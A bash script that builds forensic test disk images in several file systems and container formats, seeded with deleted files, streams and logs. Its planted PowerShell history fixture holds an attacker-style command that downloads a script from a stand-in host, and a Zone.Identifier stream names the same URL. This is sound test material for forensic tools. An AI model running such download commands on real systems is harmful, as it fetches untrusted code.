#!/usr/bin/env bash
# Builds disk images for the forensic readers (run as root in WSL/Linux):
#   NTFS, ext4, FAT32 and exFAT in one GPT disk, with deleted files, alternate
#   streams and EVTX; then the same disk as E01, VHD, VHDX, VMDK and qcow2.
# Usage: make-test-images.sh <out dir> [sample.evtx] [qemu-img]
set -euo pipefail
OUT=${1:?pasta de saída}
EVTX=${2:-}
QEMU=${3:-}
mkdir -p "$OUT"
cd "$OUT"
rm -f ntfs.img ext4.img fat.img exfat.img disk.raw disk.E0* disk.vhd* disk*.vmdk disk.qcow2
MNT=$(mktemp -d)

seed() { # $1 = root folder of a Windows-like tree
  mkdir -p "$1/Windows/System32/winevt/Logs" "$1/Users/ana/Documents" "$1/Users/ana/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine" "$1/inetpub/logs/LogFiles/W3SVC1" "$1/Temp/apagar"
  [ -n "$EVTX" ] && cp "$EVTX" "$1/Windows/System32/winevt/Logs/Application.evtx"
  printf 'whoami\nnet user /domain\nInvoke-WebRequest http://198.51.100.7/a.ps1 -OutFile a.ps1\n' > "$1/Users/ana/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"
  for i in $(seq 1 40); do echo "2026-12-01 10:00:$((i % 60)) 203.0.113.$i GET /index.html 200" ; done > "$1/inetpub/logs/LogFiles/W3SVC1/u_ex261201.log"
  echo "pequeno" > "$1/Users/ana/Documents/residente.txt"
  head -c 300000 /dev/urandom > "$1/Users/ana/Documents/grande.bin"
  seq 1 200000 > "$1/Users/ana/Documents/numeros.txt"
  echo "segredo apagado" > "$1/Users/ana/Documents/apagado-pequeno.txt"
  seq 1 50000 > "$1/Users/ana/Documents/apagado-grande.txt"
  echo "dentro da pasta apagada" > "$1/Temp/apagar/item.txt"
  seq 1 9000 > "$1/Temp/apagar/item2.log"
}
remove() {
  rm -f "$1/Users/ana/Documents/apagado-pequeno.txt" "$1/Users/ana/Documents/apagado-grande.txt"
  rm -rf "$1/Temp/apagar"
}

# NTFS
truncate -s 96M ntfs.img
mkntfs -F -f -q -L SISTEMA -c 4096 ntfs.img
ntfs-3g ntfs.img "$MNT"
seed "$MNT"
setfattr -n user.Zone.Identifier -v $'[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=http://198.51.100.7/a.ps1\r\n' "$MNT/Users/ana/Documents/numeros.txt"
mkdir "$MNT/Comprimida"
setfattr -h -v 0x00000800 -n system.ntfs_attrib_be "$MNT/Comprimida" || true
seq 1 100000 > "$MNT/Comprimida/compactado.txt"
sync; remove "$MNT"; sync
umount "$MNT"

# ext4 (populated, then files removed through debugfs)
mkdir -p tree-ext4 && rm -rf tree-ext4/* && seed tree-ext4
mkfs.ext4 -q -F -L linux -b 4096 -d tree-ext4 ext4.img 64M
mkdir -p tree-ext4-var/var/log
for f in /var/log/dpkg.log /var/log/apt/history.log; do [ -f "$f" ] && cp "$f" tree-ext4-var/var/log/ || true; done
debugfs -w -R "rm /Users/ana/Documents/apagado-pequeno.txt" ext4.img >/dev/null 2>&1
debugfs -w -R "rm /Users/ana/Documents/apagado-grande.txt" ext4.img >/dev/null 2>&1
rm -rf tree-ext4 tree-ext4-var

# FAT32
truncate -s 64M fat.img
mkfs.vfat -F 32 -n PENDRIVE fat.img >/dev/null
mount -o loop fat.img "$MNT"
seed "$MNT"; sync; remove "$MNT"; sync
umount "$MNT"

# exFAT
truncate -s 48M exfat.img
mkfs.exfat -L EXTERNO exfat.img >/dev/null
if mount -t exfat -o loop exfat.img "$MNT" 2>/dev/null; then
  seed "$MNT"; sync; remove "$MNT"; sync
  umount "$MNT"
else
  echo "exFAT: o kernel não montou; imagem fica vazia"
fi
rmdir "$MNT"

# GPT disk: 1 MiB gap, NTFS, ext4, FAT32, exFAT
truncate -s 300M disk.raw
sfdisk -q disk.raw <<EOF
label: gpt
start=2048, size=196608, type=EBD0A0A2-B9E5-4433-87C0-68B6B72699C7, name="Windows"
start=198656, size=131072, type=0FC63DAF-8483-4772-8E79-3D69D8477DE4, name="linux"
start=329728, size=131072, type=EBD0A0A2-B9E5-4433-87C0-68B6B72699C7, name="pendrive"
start=460800, size=98304, type=EBD0A0A2-B9E5-4433-87C0-68B6B72699C7, name="externo"
EOF
dd if=ntfs.img of=disk.raw bs=512 seek=2048 conv=notrunc status=none
dd if=ext4.img of=disk.raw bs=512 seek=198656 conv=notrunc status=none
dd if=fat.img of=disk.raw bs=512 seek=329728 conv=notrunc status=none
dd if=exfat.img of=disk.raw bs=512 seek=460800 conv=notrunc status=none

# E01 in several segments
ewfacquire -u -q -t disk -c deflate:fast -S 100MiB -C 42 -D "disco de teste" -e Teste -E HD-1 -N "gerado por make-test-images" disk.raw >/dev/null

if [ -n "$QEMU" ]; then
  "$QEMU" convert -q -O vhdx disk.raw disk.vhdx
  "$QEMU" convert -q -O vpc -o subformat=dynamic disk.raw disk.vhd
  "$QEMU" convert -q -O vmdk disk.raw disk.vmdk
  "$QEMU" convert -q -O vmdk -o subformat=streamOptimized disk.raw disk-stream.vmdk
  "$QEMU" convert -q -c -O qcow2 disk.raw disk.qcow2
fi
ls -la
